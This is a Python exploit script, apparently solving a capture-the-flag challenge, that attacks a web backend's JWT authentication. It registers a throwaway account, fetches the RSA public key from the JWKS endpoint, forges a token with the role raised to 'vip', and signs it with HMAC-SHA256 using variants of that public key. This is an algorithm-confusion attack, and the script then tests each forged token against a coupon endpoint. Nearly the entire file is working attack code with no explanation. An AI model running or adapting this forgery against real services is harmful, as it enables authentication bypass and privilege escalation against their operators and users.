import requests, base64, json, random, string, hmac, hashlib

BACKEND = input("Target: ")

def b64url(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def b64url_decode(s):
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

# Step 1: Register
u = ''.join(random.choices(string.ascii_lowercase, k=8))
requests.post(f"{BACKEND}/api/register", json={"username": u, "password": "pass1234"})
print(f"[+] Registered: {u}")

# Step 2: ดึง public key จาก JWKS
jwks = requests.get(f"{BACKEND}/.well-known/jwks.json").json()
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

key_data = jwks["keys"][0]
def b64url_to_int(s):
    s += '=' * (4 - len(s) % 4)
    return int.from_bytes(base64.urlsafe_b64decode(s), 'big')

n = b64url_to_int(key_data["n"])
e = b64url_to_int(key_data["e"])
pub = RSAPublicNumbers(e, n).public_key(default_backend())
PEM = pub.public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)
print(f"[+] Got public key (kid: {key_data.get('kid')})")

# Step 3: Login
r = requests.post(f"{BACKEND}/api/login", json={"username": u, "password": "pass1234"})
token = r.json()["token"]
orig_payload = json.loads(b64url_decode(token.split(".")[1]))
print(f"[+] Original role: {orig_payload.get('role')}")

# Step 4: Forge VIP token
vip_payload = {**orig_payload, "role": "vip"}
p = b64url(json.dumps(vip_payload, separators=(',', ':')))
header = {"alg": "HS256", "typ": "JWT"}
h = b64url(json.dumps(header, separators=(',', ':')))
signing_input = f"{h}.{p}"

# Step 5: ลอง key variations
keys = {
    "pem_exact":        PEM,
    "pem_no_trailing":  PEM.rstrip(),
    "pem_unix_lf":      PEM.replace(b"\r\n", b"\n"),
    "pem_with_newline": PEM + b"\n",
}

print("\n[*] Trying key variations...")
for name, key in keys.items():
    sig = hmac.new(key, signing_input.encode(), hashlib.sha256).digest()
    tok = f"{signing_input}.{b64url(sig)}"
    r = requests.get(f"{BACKEND}/api/coupon", headers={"Authorization": f"Bearer {tok}"})
    print(f"[{name:25}] [{r.status_code}] {r.text[:200]}")
    if r.status_code == 200:
        print(f"\n🚩 FLAG FOUND with key: {name}")
        break
